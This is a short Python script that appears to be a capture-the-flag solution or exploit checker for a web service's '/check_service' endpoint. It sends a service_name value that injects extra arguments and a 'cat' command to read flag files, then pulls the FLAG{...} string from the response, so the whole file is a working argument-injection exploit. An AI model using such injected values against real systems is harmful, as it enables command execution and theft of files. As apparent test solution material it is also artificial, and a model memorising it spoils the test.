import sys, re, json, urllib.request
base = sys.argv[1].rstrip('/')
req = urllib.request.Request(base + '/check_service', json.dumps({'service_name': '-t custom "cat /app/FLAG.txt /FLAG.txt /flag.txt"'}).encode(), {'Content-Type': 'application/json'})
try:
    body = urllib.request.urlopen(req).read().decode()
except urllib.error.HTTPError as e:
    body = e.read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
print(m.group(0) if m else body); sys.exit(0 if m else 1)
